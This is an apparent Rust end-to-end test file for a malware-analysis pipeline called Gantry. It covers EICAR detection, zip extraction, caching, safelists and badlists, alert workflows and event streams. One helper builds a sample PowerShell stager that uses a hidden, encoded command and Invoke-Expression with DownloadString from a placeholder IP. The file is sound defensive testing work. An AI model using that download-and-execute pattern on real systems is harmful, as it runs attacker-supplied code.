use std::collections::BTreeMap;
use std::io::{Cursor, Write};
use std::time::Duration;

use base64::Engine as _;
use chrono::{Duration as ChronoDuration, Utc};
use gantry_core::{run_housekeeping_once, EngineConfig, ExternalTaskResult, GantryEngine};
use gantry_identify::identify_bytes;
use gantry_markings::ClassificationEngine;
use gantry_models::{
    list_entry_id, AlertPriority, AlertStatus, BadlistEntry, ListEntryType, ListHashes, ListSource,
    LiveEvent, ResultSection, SafelistEntry, SectionHeuristic, ServiceSpec, ServiceStage,
    SubmissionEvent, SubmissionParams, SubmissionState, TagEntry, Verdict, Workflow,
    DEFAULT_CLASSIFICATION,
};
use gantry_store::{BlobStore, Storage};
use tempfile::tempdir;
use zip::write::SimpleFileOptions;
use zip::ZipWriter;

fn setup_engine() -> (tempfile::TempDir, GantryEngine) {
    let dir = tempdir().expect("tempdir");
    let storage = Storage::in_memory(
        dir.path().join("filestore"),
        ClassificationEngine::default(),
    )
    .expect("storage");
    storage
        .db
        .seed_default_admin("test-admin-pw", storage.markings.restricted())
        .expect("seed admin");
    let engine = GantryEngine::with_defaults(storage);
    engine.bootstrap().expect("bootstrap");
    (dir, engine)
}

fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        let opts = SimpleFileOptions::default();
        for (name, content) in entries {
            zw.start_file(*name, opts).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }
    buf.into_inner()
}

fn make_suspicious_powershell() -> Vec<u8> {
    let ps_inner =
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.42/stage2.ps1')";
    let utf16_bytes: Vec<u8> = ps_inner
        .encode_utf16()
        .flat_map(|u| u.to_le_bytes())
        .collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16_bytes);
    format!(
        "# Suspicious PowerShell stager\n\
         powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {b64}\n\
         $wc = New-Object System.Net.WebClient\n\
         Invoke-Expression ($wc.DownloadString('http://198.51.100.42/payload.ps1'))\n"
    )
    .into_bytes()
}

#[tokio::test]
async fn e2e_eicar_triggers_yara_malicious_verdict_and_creates_alert() {
    let (_dir, engine) = setup_engine();
    let mut live_rx = engine.events().subscribe_live();

    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".to_vec();
    let sub = engine
        .submit_and_wait(eicar, "eicar.com", SubmissionParams::default(), "analyst")
        .await
        .expect("submit eicar");

    assert_eq!(sub.state, SubmissionState::Completed);
    assert!(
        sub.max_score >= 500,
        "expected EICAR max_score >= 500, got {}",
        sub.max_score
    );
    assert!(
        sub.verdict >= Verdict::Malicious,
        "expected verdict >= Malicious, got {:?}",
        sub.verdict
    );
    assert!(sub.times.completed.is_some());

    // Confirm YaraScanner detected EICAR_Test_File
    let results = engine.db().get_results_batch(&sub.results).unwrap();
    let yara_res = results
        .values()
        .find(|r| r.service_name == "YaraScanner")
        .expect("YaraScanner result present");
    assert!(
        yara_res.score >= 500,
        "expected YaraScanner score >= 500, got {}",
        yara_res.score
    );
    assert!(yara_res
        .sections
        .iter()
        .any(|s| s.title_text.contains("EICAR_Test_File")));

    // Confirm Ontology records were persisted
    let ontologies = engine.db().get_ontologies_for_submission(&sub.sid).unwrap();
    assert!(!ontologies.is_empty());

    // Confirm Alert was automatically created
    let alert = engine
        .db()
        .get_alert(&sub.sid)
        .unwrap()
        .expect("alert automatically created for EICAR");
    assert_eq!(alert.sid, sub.sid);
    assert!(alert.score >= 500);
    assert_eq!(alert.priority, Some(AlertPriority::Critical));
    assert!(alert.workflows_completed);
    assert!(
        alert.al.yara.iter().any(|y| y.contains("EICAR_Test_File")),
        "expected EICAR_Test_File in alert.al.yara: {:?}",
        alert.al.yara
    );

    // Confirm LiveEvents included SubmissionCreated, AlertCreated, SubmissionCompleted
    let mut saw_created = false;
    let mut saw_alert = false;
    let mut saw_completed = false;
    while let Ok(evt) = live_rx.try_recv() {
        match evt {
            LiveEvent::SubmissionCreated(s) if s.sid == sub.sid => saw_created = true,
            LiveEvent::AlertCreated(a) if a.sid == sub.sid => saw_alert = true,
            LiveEvent::SubmissionCompleted(s) if s.sid == sub.sid => saw_completed = true,
            _ => {}
        }
    }
    assert!(saw_created, "expected LiveEvent::SubmissionCreated");
    assert!(saw_alert, "expected LiveEvent::AlertCreated");
    assert!(saw_completed, "expected LiveEvent::SubmissionCompleted");
}

#[tokio::test]
async fn e2e_zip_powershell_recursive_extraction_tree_and_summary() {
    let (_dir, engine) = setup_engine();

    let ps_bytes = make_suspicious_powershell();
    let ps_sha = identify_bytes(&ps_bytes).sha256;
    let zip_bytes = make_zip(&[("payload/stage1.ps1", &ps_bytes)]);
    let zip_sha = identify_bytes(&zip_bytes).sha256;

    let sub = engine
        .submit_and_wait(
            zip_bytes,
            "dropper.zip",
            SubmissionParams::default(),
            "analyst",
        )
        .await
        .expect("submit zip");

    assert_eq!(sub.state, SubmissionState::Completed);
    assert!(
        sub.file_count >= 2,
        "expected parent zip + extracted ps1 (plus any decoded base64 stage2), got {}",
        sub.file_count
    );
    assert!(
        sub.max_score >= 300,
        "expected high score from ps1, got {}",
        sub.max_score
    );

    // Verify child file analyzed by FrankenStrings, ScriptDocAnalyzer, and YaraScanner
    let full = engine
        .build_submission_full(&sub.sid, None)
        .unwrap()
        .expect("full submission");

    assert!(full.files.contains_key(&zip_sha));
    assert!(full.files.contains_key(&ps_sha));
    assert_eq!(full.files[&ps_sha].file_type, "code/powershell");

    let child_services: Vec<&str> = full
        .results
        .values()
        .filter(|r| r.sha256 == ps_sha)
        .map(|r| r.service_name.as_str())
        .collect();
    assert!(
        child_services.contains(&"FrankenStrings"),
        "expected FrankenStrings on child: {child_services:?}"
    );
    assert!(
        child_services.contains(&"ScriptDocAnalyzer"),
        "expected ScriptDocAnalyzer on child: {child_services:?}"
    );
    assert!(
        child_services.contains(&"YaraScanner"),
        "expected YaraScanner on child: {child_services:?}"
    );

    // Verify FileTreeNode shows parent ZIP -> child PS1
    let tree = engine.build_file_tree(&sub.sid, None).unwrap();
    assert_eq!(tree.len(), 1);
    assert_eq!(tree[0].sha256, zip_sha);
    assert_eq!(tree[0].name, vec!["dropper.zip"]);
    assert!(
        !tree[0].children.is_empty(),
        "expected extracted child in FileTree"
    );
    let ps_node = tree[0]
        .children
        .iter()
        .find(|c| c.sha256 == ps_sha)
        .expect("expected extracted PowerShell child in FileTree");
    assert_eq!(ps_node.file_type, "code/powershell");
    assert!(ps_node.score > 0);
    assert!(!ps_node.truncated);

    // Verify SubmissionSummary aggregates heuristics, ATT&CK, and tags
    let summary = engine.build_submission_summary(&sub.sid, None).unwrap();
    assert!(
        !summary.heuristics.is_empty(),
        "expected aggregated heuristics"
    );
    assert!(
        summary.attack_matrix.contains_key("execution"),
        "expected 'execution' tactic in ATT&CK matrix: {:?}",
        summary.attack_matrix.keys().collect::<Vec<_>>()
    );
    let exec_techs = &summary.attack_matrix["execution"];
    assert!(
        exec_techs.iter().any(|t| t.attack_id.starts_with("T1059")),
        "expected T1059* technique in execution tactic: {exec_techs:?}"
    );
    assert!(
        summary
            .tags
            .iter()
            .any(|t| t.tag_type == "network.static.ip" && t.value == "198.51.100.42"),
        "expected extracted IP tag in summary: {:?}",
        summary.tags
    );
}

#[tokio::test]
async fn e2e_result_caching_reuses_and_ignore_cache_bypasses() {
    let (_dir, engine) = setup_engine();
    let sample = b"Cacheable sample text for Gantry pipeline testing 12345.".to_vec();

    // Submission 1: cold cache
    let sub1 = engine
        .submit_and_wait(sample.clone(), "doc.txt", SubmissionParams::default(), "u1")
        .await
        .unwrap();
    let char_runs_after_1 = engine
        .registry()
        .get_spec("Characterize")
        .unwrap()
        .unwrap()
        .stats
        .runs;
    assert_eq!(char_runs_after_1, 1);

    let res1 = engine.db().get_results_batch(&sub1.results).unwrap();
    let char_res1 = res1
        .values()
        .find(|r| r.service_name == "Characterize")
        .unwrap()
        .clone();

    // Submission 2: warm cache (ignore_cache = false) -> reuses exact key, does not increment runs!
    let sub2 = engine
        .submit_and_wait(sample.clone(), "doc.txt", SubmissionParams::default(), "u1")
        .await
        .unwrap();
    let char_runs_after_2 = engine
        .registry()
        .get_spec("Characterize")
        .unwrap()
        .unwrap()
        .stats
        .runs;
    assert_eq!(
        char_runs_after_2, 1,
        "Characterize should have been served from cache without re-running"
    );

    let res2 = engine.db().get_results_batch(&sub2.results).unwrap();
    let char_res2 = res2
        .values()
        .find(|r| r.service_name == "Characterize")
        .unwrap();
    assert_eq!(char_res1.key, char_res2.key);
    assert_eq!(char_res1.created, char_res2.created);

    // Submission 3: ignore_cache = true -> bypasses cache, re-executes service with new key!
    let params_nocache = SubmissionParams {
        ignore_cache: true,
        ..Default::default()
    };
    let sub3 = engine
        .submit_and_wait(sample, "doc.txt", params_nocache, "u1")
        .await
        .unwrap();
    let char_runs_after_3 = engine
        .registry()
        .get_spec("Characterize")
        .unwrap()
        .unwrap()
        .stats
        .runs;
    assert_eq!(
        char_runs_after_3, 2,
        "ignore_cache = true must re-execute Characterize"
    );

    let res3 = engine.db().get_results_batch(&sub3.results).unwrap();
    let char_res3 = res3
        .values()
        .find(|r| r.service_name == "Characterize")
        .unwrap();
    assert_ne!(char_res1.key, char_res3.key);
}

#[tokio::test]
async fn e2e_safelist_drops_in_filter_and_badlist_boosts_score() {
    let (_dir, engine) = setup_engine();
    let now = Utc::now();

    // 1. Safelisted file: drops in Filter stage (subsequent stages skipped)
    let safe_bytes = b"Known good signed OS utility binary placeholder.".to_vec();
    let safe_ident = identify_bytes(&safe_bytes);
    engine
        .db()
        .put_safelist(&SafelistEntry {
            id: safe_ident.sha256.clone(),
            entry_type: ListEntryType::File,
            hashes: ListHashes {
                sha256: Some(safe_ident.sha256.clone()),
                sha1: Some(safe_ident.sha1.clone()),
                md5: Some(safe_ident.md5.clone()),
                ..Default::default()
            },
            tag: None,
            signature: None,
            file: None,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            enabled: true,
            added: now,
            updated: now,
            expiry_ts: None,
            sources: vec![ListSource {
                name: "nsrl".to_string(),
                source_type: "external".to_string(),
                reason: vec!["Known good file".to_string()],
                classification: DEFAULT_CLASSIFICATION.to_string(),
            }],
        })
        .unwrap();

    let sub_safe = engine
        .submit_and_wait(
            safe_bytes.clone(),
            "known_good.bin",
            SubmissionParams::default(),
            "analyst",
        )
        .await
        .unwrap();
    assert_eq!(sub_safe.max_score, -1000);
    assert_eq!(sub_safe.verdict, Verdict::Safe);
    let safe_results = engine.db().get_results_batch(&sub_safe.results).unwrap();
    assert_eq!(
        safe_results.len(),
        1,
        "dropped file should only have Filter-stage SafelistBadlist result, got: {:?}",
        safe_results
            .values()
            .map(|r| &r.service_name)
            .collect::<Vec<_>>()
    );
    assert_eq!(
        safe_results.values().next().unwrap().service_name,
        "SafelistBadlist"
    );

    // Same file with deep_scan = true should NOT drop
    let sub_deep = engine
        .submit_and_wait(
            safe_bytes,
            "known_good.bin",
            SubmissionParams {
                deep_scan: true,
                ..Default::default()
            },
            "analyst",
        )
        .await
        .unwrap();
    let deep_results = engine.db().get_results_batch(&sub_deep.results).unwrap();
    assert!(
        deep_results.len() > 1,
        "deep_scan = true must continue past Filter stage"
    );

    // 2. Badlisted file hash: boosts score >= 1000
    let bad_bytes = b"Totally unique malicious sample bytes 99887766.".to_vec();
    let bad_ident = identify_bytes(&bad_bytes);
    engine
        .db()
        .put_badlist(&BadlistEntry {
            id: bad_ident.sha256.clone(),
            entry_type: ListEntryType::File,
            hashes: ListHashes {
                sha256: Some(bad_ident.sha256.clone()),
                ..Default::default()
            },
            tag: None,
            signature: None,
            file: None,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            enabled: true,
            added: now,
            updated: now,
            expiry_ts: None,
            sources: vec![ListSource {
                name: "threat_intel".to_string(),
                source_type: "user".to_string(),
                reason: vec!["Known ransomware".to_string()],
                classification: DEFAULT_CLASSIFICATION.to_string(),
            }],
        })
        .unwrap();

    let sub_bad = engine
        .submit_and_wait(bad_bytes, "bad.bin", SubmissionParams::default(), "analyst")
        .await
        .unwrap();
    assert!(sub_bad.max_score >= 1000);
    assert_eq!(sub_bad.verdict, Verdict::HighlyMalicious);

    // 3. Badlisted extracted IOC tag: boosts score >= 1000 via dispatcher tag post-processing!
    let bad_tag = TagEntry {
        tag_type: "network.static.ip".to_string(),
        value: "203.0.113.99".to_string(),
    };
    engine
        .db()
        .put_badlist(&BadlistEntry {
            id: list_entry_id("tag", None, Some(&bad_tag), None),
            entry_type: ListEntryType::Tag,
            hashes: ListHashes::default(),
            tag: Some(bad_tag),
            signature: None,
            file: None,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            enabled: true,
            added: now,
            updated: now,
            expiry_ts: None,
            sources: vec![ListSource {
                name: "c2_feed".to_string(),
                source_type: "external".to_string(),
                reason: vec!["Active C2 server".to_string()],
                classification: DEFAULT_CLASSIFICATION.to_string(),
            }],
        })
        .unwrap();

    let ioc_bytes = b"beacon config server=203.0.113.99 port=443".to_vec();
    let sub_ioc = engine
        .submit_and_wait(
            ioc_bytes,
            "config.txt",
            SubmissionParams::default(),
            "analyst",
        )
        .await
        .unwrap();
    assert!(
        sub_ioc.max_score >= 1000,
        "badlisted IOC tag should boost score >= 1000, got {}",
        sub_ioc.max_score
    );
    assert_eq!(sub_ioc.verdict, Verdict::HighlyMalicious);
}

#[tokio::test]
async fn e2e_workflows_auto_triage_precedence_and_retroactive_run() {
    let (_dir, engine) = setup_engine();
    let now = Utc::now();

    // Seed two enabled workflows with different status precedence:
    // wf-mal (MALICIOUS, HIGH) MUST win over wf-nonmal (NON-MALICIOUS, LOW) on status & priority,
    // while both union their labels!
    let wf_mal = Workflow {
        workflow_id: "wf-mal".to_string(),
        name: "Auto-Malicious EICAR".to_string(),
        query: "score:>=500 AND al.yara:EICAR*".to_string(),
        classification: DEFAULT_CLASSIFICATION.to_string(),
        creator: "admin".to_string(),
        creation_date: now,
        last_edit: now,
        edited_by: "admin".to_string(),
        labels: vec!["EICAR_AUTO".to_string(), "CONFIRMED".to_string()],
        priority: Some(AlertPriority::High),
        status: Some(AlertStatus::Malicious),
        enabled: true,
        hit_count: 0,
        first_seen: None,
        last_seen: None,
        origin: Some("gantry".to_string()),
    };
    let wf_nonmal = Workflow {
        workflow_id: "wf-nonmal".to_string(),
        name: "Secondary Tagger".to_string(),
        query: "score:>=500".to_string(),
        classification: DEFAULT_CLASSIFICATION.to_string(),
        creator: "admin".to_string(),
        creation_date: now,
        last_edit: now,
        edited_by: "admin".to_string(),
        labels: vec!["AUDITED".to_string()],
        priority: Some(AlertPriority::Low),
        status: Some(AlertStatus::NonMalicious),
        enabled: true,
        hit_count: 0,
        first_seen: None,
        last_seen: None,
        origin: Some("gantry".to_string()),
    };
    engine.db().put_workflow(&wf_nonmal).unwrap();
    engine.db().put_workflow(&wf_mal).unwrap();

    // Submit EICAR -> auto-creates alert & evaluates workflows
    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".to_vec();
    let sub = engine
        .submit_and_wait(eicar, "eicar.com", SubmissionParams::default(), "analyst")
        .await
        .unwrap();

    let alert = engine.db().get_alert(&sub.sid).unwrap().expect("alert");
    assert_eq!(alert.status, Some(AlertStatus::Malicious));
    assert_eq!(alert.priority, Some(AlertPriority::High));
    assert!(alert.labels.contains(&"EICAR_AUTO".to_string()));
    assert!(alert.labels.contains(&"CONFIRMED".to_string()));
    assert!(alert.labels.contains(&"AUDITED".to_string()));
    assert_eq!(alert.events.len(), 2);
    assert_eq!(alert.events[0].entity_id, "wf-mal");
    assert_eq!(alert.events[1].entity_id, "wf-nonmal");

    let wf_mal_after = engine.db().get_workflow("wf-mal").unwrap().unwrap();
    assert_eq!(wf_mal_after.hit_count, 1);
    assert!(wf_mal_after.last_seen.is_some());

    // Now submit a second alert with NO matching workflow status (score < 500, generate_alert = true)
    let low_sub = engine
        .submit_and_wait(
            b"harmless note for retro workflow".to_vec(),
            "note.txt",
            SubmissionParams {
                generate_alert: true,
                ..Default::default()
            },
            "analyst",
        )
        .await
        .unwrap();
    let low_alert_before = engine.db().get_alert(&low_sub.sid).unwrap().unwrap();
    assert_eq!(low_alert_before.status, None);
    assert_eq!(low_alert_before.priority, Some(AlertPriority::Low));

    // Add a retroactive workflow targeting all alerts and run it retroactively!
    let wf_retro = Workflow {
        workflow_id: "wf-retro".to_string(),
        name: "Retroactive Escalation".to_string(),
        query: "*".to_string(),
        classification: DEFAULT_CLASSIFICATION.to_string(),
        creator: "admin".to_string(),
        creation_date: now,
        last_edit: now,
        edited_by: "admin".to_string(),
        labels: vec!["RETRO_REVIEWED".to_string()],
        priority: Some(AlertPriority::Medium),
        status: Some(AlertStatus::Assess),
        enabled: true,
        hit_count: 0,
        first_seen: None,
        last_seen: None,
        origin: None,
    };
    engine.db().put_workflow(&wf_retro).unwrap();

    let (matched, updated) = engine.run_workflow_retroactive("wf-retro").unwrap();
    assert_eq!(matched, 2);
    assert_eq!(updated, 2);

    // EICAR alert got RETRO_REVIEWED label but retained its decided MALICIOUS status & HIGH priority
    let eicar_after = engine.db().get_alert(&sub.sid).unwrap().unwrap();
    assert!(eicar_after.labels.contains(&"RETRO_REVIEWED".to_string()));
    assert_eq!(eicar_after.status, Some(AlertStatus::Malicious));
    assert_eq!(eicar_after.priority, Some(AlertPriority::High));

    // Low alert had no prior workflow decision -> got ASSESS status, MEDIUM priority, & label!
    let low_after = engine.db().get_alert(&low_sub.sid).unwrap().unwrap();
    assert!(low_after.labels.contains(&"RETRO_REVIEWED".to_string()));
    assert_eq!(low_after.status, Some(AlertStatus::Assess));
    assert_eq!(low_after.priority, Some(AlertPriority::Medium));

    // Running again is idempotent: matches 2, updates 0!
    let (matched2, updated2) = engine.run_workflow_retroactive("wf-retro").unwrap();
    assert_eq!(matched2, 2);
    assert_eq!(updated2, 0);

    let wf_retro_after = engine.db().get_workflow("wf-retro").unwrap().unwrap();
    assert_eq!(wf_retro_after.hit_count, 2);
}

#[tokio::test]
async fn e2e_live_submission_event_stream_ordering() {
    let (_dir, engine) = setup_engine();

    let ps_bytes = make_suspicious_powershell();
    let zip_bytes = make_zip(&[("payload.ps1", &ps_bytes)]);

    let (sub, mut rx) = engine
        .submit_bytes_with_stream(
            zip_bytes,
            "stream_test.zip",
            SubmissionParams::default(),
            "analyst",
        )
        .await
        .unwrap();

    let mut events = Vec::new();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    loop {
        let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
        let evt = tokio::time::timeout(remaining, rx.recv())
            .await
            .expect("timed out waiting for submission event")
            .expect("broadcast recv ok");
        let is_done = matches!(evt, SubmissionEvent::Completed { .. });
        events.push(evt);
        if is_done {
            break;
        }
    }

    assert!(
        events.len() >= 4,
        "expected Start, Result(s), FileExtracted, Completed; got {events:?}"
    );

    // 1. First event MUST be Start
    assert!(
        matches!(&events[0], SubmissionEvent::Start { sid } if sid == &sub.sid),
        "first event must be Start, got {:?}",
        events[0]
    );

    // 2. Last event MUST be Completed
    assert!(
        matches!(
            events.last().unwrap(),
            SubmissionEvent::Completed { sid, submission }
                if sid == &sub.sid && submission.state == SubmissionState::Completed
        ),
        "last event must be Completed, got {:?}",
        events.last()
    );

    // 3. Intermediate events contain both Result and FileExtracted in valid order
    let first_result_idx = events
        .iter()
        .position(|e| matches!(e, SubmissionEvent::Result { .. }))
        .expect("at least one Result event");
    let extracted_idx = events
        .iter()
        .position(|e| {
            matches!(
                e,
                SubmissionEvent::FileExtracted { service, name, .. }
                    if service == "Extract" && name == "payload.ps1"
            )
        })
        .expect("FileExtracted event from Extract service");
    let completed_idx = events.len() - 1;

    assert!(0 < first_result_idx && first_result_idx < completed_idx);
    assert!(0 < extracted_idx && extracted_idx < completed_idx);
}

#[tokio::test]
async fn e2e_bootstrap_preserves_overrides_external_worker_and_housekeeping() {
    let dir = tempdir().unwrap();
    let storage = Storage::in_memory(
        dir.path().join("filestore"),
        ClassificationEngine::default(),
    )
    .unwrap();
    let config = EngineConfig {
        housekeeping_interval_secs: 1,
        heartbeat_interval_secs: 1,
        ..Default::default()
    };
    let engine = GantryEngine::new(storage, config);
    engine.bootstrap().unwrap();

    // 1. User overrides on a built-in service survive re-bootstrap()
    let mut char_spec = engine.registry().get_spec("Characterize").unwrap().unwrap();
    char_spec.enabled = false;
    char_spec.timeout = 123;
    char_spec
        .config
        .insert("custom_flag".to_string(), serde_json::json!(true));
    char_spec.rejects = Some("image/.*".to_string());
    char_spec.stage = ServiceStage::Post;
    let shipped = char_spec.accepts.clone();
    engine
        .registry()
        .update_service_spec(char_spec.clone())
        .unwrap();
    // What an older version shipped, which nobody chose.
    char_spec.accepts = "text/.*".to_string();
    char_spec.customized = vec!["rejects".to_string(), "stage".to_string()];
    engine.db().put_service(&char_spec).unwrap();

    engine.bootstrap().unwrap();
    let reloaded = engine.registry().get_spec("Characterize").unwrap().unwrap();
    assert_eq!(reloaded.rejects.as_deref(), Some("image/.*"));
    assert_eq!(reloaded.stage, ServiceStage::Post);
    assert_eq!(reloaded.accepts, shipped);
    assert_eq!(reloaded.customized, ["rejects", "stage"]);
    assert!(!reloaded.enabled);
    assert_eq!(reloaded.timeout, 123);
    assert_eq!(
        reloaded.config.get("custom_flag"),
        Some(&serde_json::json!(true))
    );

    // 2. External worker registration, polling, blob download, and result submission
    let ext_spec = ServiceSpec {
        name: "ExternalDemo".to_string(),
        version: "1.0.0".to_string(),
        description: "External test worker".to_string(),
        category: "External".to_string(),
        stage: ServiceStage::Secondary,
        enabled: true,
        is_external: true,
        accepts: ".*".to_string(),
        rejects: None,
        timeout: 15,
        disable_cache: false,
        default_result_classification: DEFAULT_CLASSIFICATION.to_string(),
        submission_params: Vec::new(),
        config: BTreeMap::new(),
        heuristics: Vec::new(),
        stats: Default::default(),
        customized: Vec::new(),
    };
    engine.registry().register_external(ext_spec).unwrap();

    let worker_queue = engine.external_queue();
    let worker_fs = engine.filestore().clone();
    let worker_handle = tokio::spawn(async move {
        let mut handled = 0usize;
        while let Some(task) = worker_queue
            .poll_task("ExternalDemo", Duration::from_secs(5))
            .await
        {
            let blob = worker_fs
                .get(&task.sha256)
                .await
                .unwrap()
                .expect("blob downloadable");
            assert!(!blob.is_empty());

            let mut sec = ResultSection::new("External Worker Finding");
            sec.heuristic = Some(SectionHeuristic {
                heur_id: "EXT-DEMO-1".to_string(),
                name: "External Detection".to_string(),
                score: 400,
                signatures: BTreeMap::new(),
                attack_ids: vec!["T1059".to_string()],
                description: Some("Flagged by external worker".to_string()),
                signature_id: None,
            });

            worker_queue
                .complete_task(ExternalTaskResult {
                    task_id: task.task_id,
                    service_name: "ExternalDemo".to_string(),
                    service_version: Some("1.0.0".to_string()),
                    service_tool_version: Some("ext-v1".to_string()),
                    classification: None,
                    sections: vec![sec],
                    extracted: Vec::new(),
                    supplementary: Vec::new(),
                    drop_file: false,
                    temp_submission_data: BTreeMap::new(),
                    error: None,
                })
                .unwrap();
            handled += 1;
            if handled >= 2 {
                break;
            }
        }
    });

    let sub = engine
        .submit_and_wait(
            b"external worker payload".to_vec(),
            "ext.txt",
            SubmissionParams::default(),
            "admin",
        )
        .await
        .unwrap();
    assert!(sub.max_score >= 400);

    // 3. Submit by hash & Resubmit
    let hash_sub = engine
        .submit_hash(&sub.files[0].sha256, SubmissionParams::default(), "admin")
        .await
        .unwrap();
    let hash_done = engine
        .wait_for_submission(&hash_sub.sid, Duration::from_secs(10))
        .await
        .unwrap();
    assert_eq!(hash_done.state, SubmissionState::Completed);

    let resub = engine.resubmit(&sub.sid, "admin").await.unwrap();
    assert_eq!(resub.params.psid.as_deref(), Some(sub.sid.as_str()));
    let resub_done = engine
        .wait_for_submission(&resub.sid, Duration::from_secs(10))
        .await
        .unwrap();
    assert_eq!(resub_done.state, SubmissionState::Completed);
    worker_handle.abort();

    // 4. Housekeeping expiry purge & Heartbeat broadcast
    let mut expired_sub = resub_done.clone();
    expired_sub.expiry_ts = Some(Utc::now() - ChronoDuration::hours(1));
    engine.db().put_submission(&expired_sub).unwrap();
    run_housekeeping_once(engine.storage()).await;
    assert!(engine
        .db()
        .get_submission(&expired_sub.sid)
        .unwrap()
        .is_none());

    let mut live_rx = engine.events().subscribe_live();
    engine.start_housekeeping();
    let hb = tokio::time::timeout(Duration::from_secs(3), async {
        loop {
            if let Ok(LiveEvent::Heartbeat(val)) = live_rx.recv().await {
                break val;
            }
        }
    })
    .await
    .expect("received LiveEvent::Heartbeat");
    assert!(hb.get("uptime_secs").is_some());
    assert!(hb.get("queue_depth").is_some());
    engine.stop_housekeeping().await;
    assert_eq!(engine.queue_depth(), 0);
}

#[tokio::test]
async fn e2e_service_timeout_cycle_safe_tree_and_tag_safelisting() {
    use async_trait::async_trait;
    use gantry_models::{ErrorType, ServiceSelection};
    use gantry_services::{GantryService, ServiceOutput, ServiceRequest};
    use gantry_store::SubmissionFileEdge;
    use std::sync::Arc;

    struct SlowTimeoutService;

    #[async_trait]
    impl GantryService for SlowTimeoutService {
        fn spec(&self) -> ServiceSpec {
            ServiceSpec {
                name: "SlowTimeout".to_string(),
                version: "0.1.0".to_string(),
                description: "Intentionally exceeds timeout".to_string(),
                category: "Test".to_string(),
                stage: ServiceStage::Post,
                enabled: true,
                is_external: false,
                accepts: ".*".to_string(),
                rejects: None,
                timeout: 1,
                disable_cache: true,
                default_result_classification: DEFAULT_CLASSIFICATION.to_string(),
                submission_params: Vec::new(),
                config: BTreeMap::new(),
                heuristics: Vec::new(),
                stats: Default::default(),
                customized: Vec::new(),
            }
        }

        async fn execute(&self, _req: &ServiceRequest) -> anyhow::Result<ServiceOutput> {
            tokio::time::sleep(Duration::from_secs(5)).await;
            Ok(ServiceOutput::default())
        }
    }

    let (_dir, engine) = setup_engine();
    engine
        .registry()
        .register_native(Arc::new(SlowTimeoutService));
    engine.bootstrap().unwrap();

    // 1. Service timeout captures AnalysisError and emits SubmissionEvent::Error
    let (sub, mut rx) = engine
        .submit_bytes_with_stream(
            b"timeout check payload".to_vec(),
            "slow.txt",
            SubmissionParams {
                services: ServiceSelection {
                    selected: vec!["SlowTimeout".to_string()],
                    ..Default::default()
                },
                ..Default::default()
            },
            "analyst",
        )
        .await
        .unwrap();

    let mut saw_error_event = false;
    while let Ok(evt) = tokio::time::timeout(Duration::from_secs(5), rx.recv()).await {
        match evt.unwrap() {
            SubmissionEvent::Error { service, .. } if service == "SlowTimeout" => {
                saw_error_event = true;
            }
            SubmissionEvent::Completed { .. } => break,
            _ => {}
        }
    }
    assert!(
        saw_error_event,
        "expected SubmissionEvent::Error on timeout"
    );
    let finished = engine.db().get_submission(&sub.sid).unwrap().unwrap();
    assert_eq!(finished.state, SubmissionState::Completed);
    assert_eq!(finished.error_count, 1);
    let errs = engine.db().get_errors_batch(&finished.errors).unwrap();
    let err = errs.values().next().unwrap();
    assert_eq!(err.error_type, ErrorType::ServiceBusy);
    assert!(err.message.contains("timed out"));

    // 2. Cycle-safe file tree builder handles A -> B -> A edges cleanly without recursing infinitely
    let root_sha = finished.files[0].sha256.clone();
    let child_sha = "1111111111111111111111111111111111111111111111111111111111111111".to_string();
    engine
        .db()
        .upsert_submission_file_edge(&SubmissionFileEdge {
            sid: finished.sid.clone(),
            sha256: child_sha.clone(),
            parent_sha256: Some(root_sha.clone()),
            name: "child.bin".to_string(),
            depth: 1,
            is_supplementary: false,
            result_keys: Vec::new(),
        })
        .unwrap();
    engine
        .db()
        .upsert_submission_file_edge(&SubmissionFileEdge {
            sid: finished.sid.clone(),
            sha256: root_sha.clone(),
            parent_sha256: Some(child_sha.clone()),
            name: "cycle_back.bin".to_string(),
            depth: 2,
            is_supplementary: false,
            result_keys: Vec::new(),
        })
        .unwrap();

    let tree = engine.build_file_tree(&finished.sid, None).unwrap();
    assert_eq!(tree.len(), 1);
    assert_eq!(tree[0].children.len(), 1);
    assert_eq!(tree[0].children[0].children.len(), 1);
    assert!(
        tree[0].children[0].children[0].truncated,
        "cyclic back-edge must be marked truncated"
    );

    // 3. Tag safelisting moves safelisted IOC into section.safelisted_tags
    let now = Utc::now();
    let safe_tag = TagEntry {
        tag_type: "network.static.ip".to_string(),
        value: "198.51.100.77".to_string(),
    };
    engine
        .db()
        .put_safelist(&SafelistEntry {
            id: list_entry_id("tag", None, Some(&safe_tag), None),
            entry_type: ListEntryType::Tag,
            hashes: ListHashes::default(),
            tag: Some(safe_tag),
            signature: None,
            file: None,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            enabled: true,
            added: now,
            updated: now,
            expiry_ts: None,
            sources: vec![ListSource {
                name: "corp_allowlist".to_string(),
                source_type: "user".to_string(),
                reason: vec!["Internal test range".to_string()],
                classification: DEFAULT_CLASSIFICATION.to_string(),
            }],
        })
        .unwrap();

    let sub_sl = engine
        .submit_and_wait(
            b"endpoint=198.51.100.77".to_vec(),
            "endpoint.txt",
            SubmissionParams {
                services: ServiceSelection {
                    selected: vec!["FrankenStrings".to_string()],
                    ..Default::default()
                },
                ..Default::default()
            },
            "analyst",
        )
        .await
        .unwrap();
    let summary = engine.build_submission_summary(&sub_sl.sid, None).unwrap();
    assert!(
        summary
            .tags
            .iter()
            .any(|t| t.value == "198.51.100.77" && t.safelisted),
        "expected 198.51.100.77 marked safelisted in summary: {:?}",
        summary.tags
    );
}
